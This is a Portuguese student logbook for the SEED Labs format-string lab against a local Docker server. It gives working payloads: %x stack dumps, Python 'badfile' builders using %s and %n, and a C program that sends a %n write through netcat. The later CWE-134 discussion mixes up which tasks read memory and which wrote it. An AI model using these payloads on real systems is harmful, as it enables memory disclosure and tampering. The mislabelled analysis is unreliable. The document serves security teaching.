# Trabalho realizado na semana #6

# SEED Labs – Format-String Vulnerability Lab

## Objetivo
O objetivo do trabalho desta semana é compreender em detalhe os ataques por manipulação de format strings. 
Para tal, utilizaremos o tutorial do SEED Labs (https://seedsecuritylabs.org/Labs_20.04/Software/Format_String/) e os ficheiros auxiliares disponíveis na pasta `category-software/Format_String` no repositório GitHub da SEED Labs (https://github.com/seed-labs/seed-labs), com foco em programas binários de 32 bits.

## Setup
Conforme indicado no guião, inicialmente executámos o seguinte comando para desativar a aleatorização do espaço de endereçamento, facilitando assim o ataque.

```bash
sudo sysctl -w kernel.randomize_va_space=0
```

Compilámos o programa utilizando `make` e copiámos o binário para a pasta destinada aos contentores Docker com `make install`.

![setup](assets/LOGBOOK_6_images/setup.png)

Posteriormente, executámos `docker-compose build` e `docker-compose up`. Abrimos um segundo terminal para interagir com os servidores recém-configurados, cada um executando uma instância do programa vulnerável. As mensagens do programa foram exibidas no primeiro terminal.

---

## Questão 1

### Task 1: Crashing the Program

Ao executar `$ echo hello | nc 10.9.0.5 9090` no segundo terminal, observamos a exibição de uma mensagem de sucesso no terminal do servidor. Isso confirma que o programa vulnerável foi executado conforme esperado.

![Task1](assets/LOGBOOK_6_images/Task1.png)

Para causar a falha, executámos no cliente o comando ```echo %s | nc 10.9.0.5 9090``` e pressionámos ```Ctrl + C```. Isto impediu o servidor de imprimir a mensagem de sucesso. O especificador de formato ```%s``` instrui o programa a procurar uma string que termine com o caracter de escape (```\0```). Dado que o programa aceita até 1500 bytes de entrada, o programa não consegue encontrar o caracter de escape dentro desse limite.

![Task1.1](assets/LOGBOOK_6_images/Task1.1.png)

### Task 2: Printing Out the Server Program’s Memory

#### <u>Task 2A:  Stack Data</u>
Se fornecermos, do lado do cliente, um _input_ começado por ```GGGG``` através de ```echo GGGG | nc 10.9.0.5 9090```, sabemos que atingimos a região de memória correspondente a esses caracteres quando, do lado do servidor, verificamos ```47474747```, que representa os primeiros 4 bytes do nosso _input_.

Por conseguinte, ao ser executado o comando ```echo GGGG%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x%x | nc 10.9.0.5 9090``` (```GGGG``` seguido de 64 ```%x```), podemos observar do lado do servidor, ```47474747```.

![Task2A](assets/LOGBOOK_6_images/Task2A.png)

#### <u>Task 2B:  Heap Data</u>

Para esta tarefa, vamos gerar um ficheiro chamado `badfile`, que será usado como _input_ para explorar uma vulnerabilidade no programa servidor.

De acordo com os dados obtidos pelo servidor, o endereço de memória que contém a mensagem secreta é `0x080b4008`. Utilizaremos esta informação para construir o _buffer_ do ficheiro de forma a explorar a vulnerabilidade.

Utilizando Python, criamos o seguinte _script_ para gerar o ficheiro `badfile`:

```python
#!/usr/bin/python3
import sys

N = 1500
content = bytearray(0x0 for i in range(N))

address = 0x080b4008
content[0:4] = (address).to_bytes(4, byteorder='little')

s = (".%x" * 63) + ".%s"
fmt = s.encode('latin-1')
content[4:4+len(fmt)] = fmt

with open('badfile', 'wb') as f:
    f.write(content)
```

Passos que o _script_ realiza:

- **Inicialização do _buffer_ (linha 4):** Criamos um _buffer_ chamado `content` com 1500 bytes, todos inicializados a `0x0`. Este será o _input_ malicioso.
  
- **Definição do Endereço (linhas 6-7):** Especificamos o endereço de memória `0x080b4008` no início do _buffer_, considerando a arquitetura _little-endian_. Os primeiros 4 bytes do _buffer_ ficam configurados como `\x08\x40\x0b\x08`.

- **Formatação e Salto na Memória (linhas 9-11):** Criamos uma _string_ com 63 ocorrências de `.%x` e uma ocorrência final de `%s`. Esta estrutura faz com que o programa avance por 63 posições de memória e depois interprete o endereço inicial como uma _string_ a ser impressa.

- **Escrita do Ficheiro (linhas 13-14):** Salvamos o conteúdo do _buffer_ no ficheiro `badfile`.

Com o ficheiro `badfile` gerado, podemos enviá-lo para o programa vulnerável no servidor. Para fazer isso, no terminal do cliente, executámos o seguinte comando:

```bash
cat badfile | nc 10.9.0.5 9090
```
Ao fazer isso, o servidor retorna a mensagem secreta, conforme esperado:

![Task2B](assets/LOGBOOK_6_images/Task2B.png)


### Task 3:  Modifying the Server Program’s Memory

#### <u>Task 3.A: Change the value to a different value</u>

Para a realização desta tarefa, o procedimento foi bastante semelhante ao realizados na tarefa anterior. A partir do _output_ do servidor, identificamos que o endereço da variável `target` (a que queremos modificar) é `0x80e5068`.

Para gerar o _input_ malicioso, utilizámos um pequeno _script_ em Python que constrói o ficheiro `badfile`:

```python
#!/usr/bin/python3
import sys

N = 1500
content = bytearray(0x0 for i in range(N))

address = 0x080e5068
content[0:4] = (address).to_bytes(4, byteorder='little')

s = (".%x" * 63) + ".%n\n"
fmt = s.encode('latin-1')
content[4:4+len(fmt)] = fmt

with open('badfile', 'wb') as f:
    f.write(content)
```

Passos que o _script_ realiza:

- **Linha 6:** Define o endereço de memória da variável que queremos alterar, colocando-o no início do _input_.
- **Linha 9:** Utilizamos `.%x` repetido 63 vezes, fazendo com que `printf` avance 63 posições de memória até chegar ao início do _input_. Na posição seguinte, estará o endereço da nossa variável `target`.
- **Linha 9 (continuação):** Ao invés de `"%s"`, usamos `"%n"` para modificar o valor na posição de memória especificada. A sequência termina com `\n`, que gera uma nova linha no _output_ e facilita a leitura.


Após o ficheiro `badfile` ser gerado, podemos enviá-lo para o programa vulnerável no servidor executando:

```bash
cat badfile | nc 10.9.0.5 9090
```

No lado do servidor, o valor da variável `target` é alterado conforme esperado:

![Task3A](assets/LOGBOOK_6_images/Task3A.png)

#### <u>Task 3.B: Change the value to 0x5000</u>

Sabemos que o especificador `%n` permite escrever o número total de caracteres impressos até o momento no _output_. Considerando que o valor desejado para a variável-alvo é `0x5000` (ou `20480` em decimal), precisamos criar um _input_ com exatamente 20480 caracteres até chegar ao `%n`.

Para realizar esse ataque, utilizamos o seguinte programa em C:

```c
#include <string.h>
#include <stdlib.h>

int main() {
    char input[] = "echo \x68\x50\x0e\x08%.19980X%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%08x%n | nc 10.9.0.5 9090";

    system(input);
    return 0;
}
```

- **Endereço da Variável-Alvo (Bytes Iniciais):** O _input_ inicia com o endereço da posição de memória a ser alterada, inserido na ordem _little-endian_ (`\x68\x50\x0e\x08`).
  
- **Quantidade de Caracteres Necessários (`%.19980X`):** Para atingir os 20480 caracteres necessários antes de `%n`, adicionamos `%.19980X`, que gera 19980 caracteres automaticamente.

- **Formato `%08x` para Avançar na Memória:** Usamos `%08x` repetidamente para ler 63 posições de memória, imprimindo exatamente 8 caracteres por posição (zeros incluídos). Isso adiciona 504 caracteres ao _output_ (`63 * 8 = 504`), complementando os caracteres já presentes, perfazendo o total desejado.

Assim, o _input_ preenche o total de 20480 caracteres antes de `%n`, o que altera o valor da variável-alvo.

Depois de compilar o programa, ele executa automaticamente o envio do _input_ para o servidor através de uma ligação _netcat_:

```bash
cat badfile | nc 10.9.0.5 9090
```

### Resultado do Ataque

O _output_ do servidor reflete a modificação esperada na variável-alvo:

![Task3B](assets/LOGBOOK_6_images/Task3B.png)

Após uma série de zeros, o valor final da variável-alvo é atualizado conforme pretendido:

![Task3B2](assets/LOGBOOK_6_images/Task3B2.png)


---

## Questão 2
### Análise da Vulnerabilidade CWE-134 e a Alocação da `Format String` na Stack

Na Task 2.A, e no programa vulnerável em geral, o ataque de `format string` funciona porque a string formatada está alocada na stack, o que facilita a manipulação da memória. A vulnerabilidade explorada está descrita pela CWE-134, que se refere à falha de segurança ocorrida quando a entrada de um usuário é utilizada diretamente como uma `format string` sem a devida validação ou sanitização. Isso permite que um atacante manipule o comportamento do programa, utilizando caracteres de formatação (`%x`, `%s`, `%n`, etc.) para acessar ou modificar áreas de memória.

### A `Format String` deve estar sempre na stack para existir a vulnerabilidade?

Não, a vulnerabilidade de `format string` não depende da alocação da string na stack. O fator chave para essa vulnerabilidade é a falta de validação ou filtragem adequada da entrada do usuário, permitindo que ele forneça strings com formatos especiais que o programa interpreta sem restrições. 

Independentemente da localização da `format string` (stack ou heap), a vulnerabilidade pode ser explorada se a entrada não for tratada corretamente. No entanto, a localização da `format string` na memória pode afetar a facilidade e o tipo de exploração:

- **Stack**: A stack segue uma estrutura LIFO (Last In, First Out), o que torna a organização da memória mais previsível. Com isso, um atacante pode facilmente explorar o layout da memória, manipulando variáveis locais ou endereços de retorno. Isso facilita ataques de leitura e escrita na memória, bem como a execução de código arbitrário, uma vez que a organização da stack é bem definida e os ponteiros para variáveis e funções estão próximos uns dos outros.
  
- **Heap**: A heap é uma área de memória mais dinâmica e fragmentada, com uma alocação menos previsível do que a stack. Embora a vulnerabilidade de `format string` possa ainda existir na heap, a exploração seria mais complexa. Isso ocorre porque a heap não segue uma estrutura rígida como a stack, o que torna o acesso direto às variáveis mais difícil, exigindo manipulação de ponteiros e estruturação de ataques mais elaborados.

### Ataques que não funcionariam com a `Format String` na Heap 

Ao comparar as tarefas realizadas, podemos avaliar como a localização da `format string` impactaria a eficácia de diferentes tipos de ataques. Vamos analisar dois tipos principais de ataques e como a localização na heap poderia afetá-los:

#### 1. **Ataques de Modificação Direta (Task 2.A)**

Na Task 2.A, o ataque de modificação direta depende do acesso direto e previsível à `format string` na stack. A previsibilidade do layout da stack permite que o atacante manipule diretamente variáveis e endereços de memória próximos à `format string` para alterar o comportamento do programa. A stack segue uma estrutura LIFO, o que torna o acesso a dados locais e variáveis de função fácil de manipular.

- **Se a `format string` estivesse na heap**, o ataque de modificação direta seria mais complexo. A heap não possui uma organização previsível como a stack. As variáveis alocadas na heap são mais dispersas e fragmentadas, o que significa que o atacante teria mais dificuldade em prever a posição exata das variáveis e endereços. Além disso, o gerenciamento da heap envolve alocações dinâmicas que podem mudar a cada execução do programa, tornando mais difícil para o atacante manipular a memória de forma eficiente.

#### 2. **Ataques de Leitura de Memória (Task 1)**

Na Task 1, o ataque de leitura de memória se aproveita da capacidade de um atacante acessar e exibir valores da memória usando a `format string` (por exemplo, com `%x` para imprimir valores em formato hexadecimal). A stack permite uma exploração fácil, já que o layout de memória é previsível e as variáveis estão localizadas de maneira próxima umas das outras.

- **Se a `format string` estivesse na heap**, o ataque de leitura de memória ainda poderia ser possível, mas a complexidade aumentaria. A heap é menos previsível, com variáveis e dados alocados em diferentes locais, o que dificultaria para o atacante localizar a informação desejada. A exploração dependeria de conseguir acessar ponteiros específicos ou realizar uma série de operações complexas para mapear a localização de dados desejados. Embora ainda seja possível, o ataque na heap requereria uma maior compreensão da estrutura interna da alocação de memória e do gerenciamento de ponteiros, o que aumenta a complexidade do ataque.

### Resumo

- **A vulnerabilidade de `format string` não depende da alocação na stack**: O que é crucial para a vulnerabilidade é a falta de sanitização da entrada do usuário. Mesmo que a `format string` esteja na heap, a exploração pode ocorrer se o código não verificar ou limpar a entrada adequadamente.
  
- **Ataques que seriam mais difíceis com a `format string` na heap**: O ataque de modificação direta (Task 2.A) seria mais complicado, pois a estrutura da heap é menos previsível e fragmentada. Além disso, ataques de leitura de memória (Task 1) ainda poderiam ser realizados, mas com maior complexidade devido à necessidade de encontrar e acessar dados em locais dispersos da heap.

Em suma, enquanto a localização da `format string` na stack facilita certos tipos de ataques devido à previsibilidade da memória, a vulnerabilidade de `format string` em si pode ser explorada independentemente da localização na memória, contanto que a entrada do usuário não seja adequadamente sanitizada.

---

## Conclusão
O trabalho desta semana permitiu aprofundar o entendimento sobre `format string vulnerabilities` e a forma como essas vulnerabilidades podem ser exploradas em ambientes de 32 bits. As atividades reforçaram a importância de sanitizar as entradas de usuários e mostraram os riscos ao não seguir essas práticas. Em futuras práticas, serão exploradas proteções contra tais vulnerabilidades.